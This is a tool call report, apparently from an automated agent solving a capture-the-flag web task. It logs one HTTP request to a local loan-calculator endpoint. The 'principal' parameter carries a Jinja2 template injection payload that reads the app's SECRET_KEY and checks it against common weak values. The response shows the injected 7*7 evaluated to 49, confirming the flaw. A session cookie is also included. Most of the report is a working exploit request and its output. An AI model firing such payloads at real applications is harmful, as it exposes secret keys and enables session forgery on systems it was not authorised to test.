# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: secret_key_common_weak_match
- **Call ID**: 3JDHMWEsQvl0r9vYdjbK1BtOptz

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%set k='SECRET' ~ ('%c' % 95) ~ 'KEY'%}{%set v = ('%(' ~ k ~ ')s') % config%}{%if v == 'dev'%}{%print(1)%}{%endif%}{%if v == 'secret'%}{%print(2)%}{%endif%}{%if v == 'changeme'%}{%print(3)%}{%endif%}{%if v == 'key'%}{%print(4)%}{%endif%}{%if v == 'password'%}{%print(5)%}{%endif%}{%if v == 'test'%}{%print(6)%}{%endif%}{%if v == 'flag'%}{%print(7)%}{%endif%}{%if v == 'D4SCTF'%}{%print(8)%}{%endif%}{%if v == 'admin'%}{%print(9)%}{%endif%}{%if v == 'hello'%}{%print(0)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (1222 bytes):
GET /total_loan_payments?principal=%7B%25set+k%3D%27SECRET%27+~+%28%27%25c%27+%25+95%29+~+%27KEY%27%25%7D%7B%25set+v+%3D+%28%27%25%28%27+~+k+~+%27%29s%27%29+%25+config%25%7D%7B%25if+v+%3D%3D+%27dev%27%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25if+v+%3D%3D+%27secret%27%25%7D%7B%25print%282%29%25%7D%7B%25endif%25%7D%7B%25if+v+%3D%3D+%27changeme%27%25%7D%7B%25print%283%29%25%7D%7B%25endif%25%7D%7B%25if+v+%3D%3D+%27key%27%25%7D%7B%25print%284%29%25%7D%7B%25endif%25%7D%7B%25if+v+%3D%3D+%27password%27%25%7D%7B%25print%285%29%25%7D%7B%25endif%25%7D%7B%25if+v+%3D%3D+%27test%27%25%7D%7B%25print%286%29%25%7D%7B%25endif%25%7D%7B%25if+v+%3D%3D+%27flag%27%25%7D%7B%25print%287%29%25%7D%7B%25endif%25%7D%7B%25if+v+%3D%3D+%27D4SCTF%27%25%7D%7B%25print%288%29%25%7D%7B%25endif%25%7D%7B%25if+v+%3D%3D+%27admin%27%25%7D%7B%25print%289%29%25%7D%7B%25endif%25%7D%7B%25if+v+%3D%3D+%27hello%27%25%7D%7B%25print%280%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 98ns, connect: 202.103µs, server: 20.504434ms, total: 21.186583ms
[info] response: HTTP/1.1 200 OK (body size: 133)
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-3692208791.txt
[info] response packet (376 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:51:10 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 133


        { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
``````````

## STDERR

(empty)
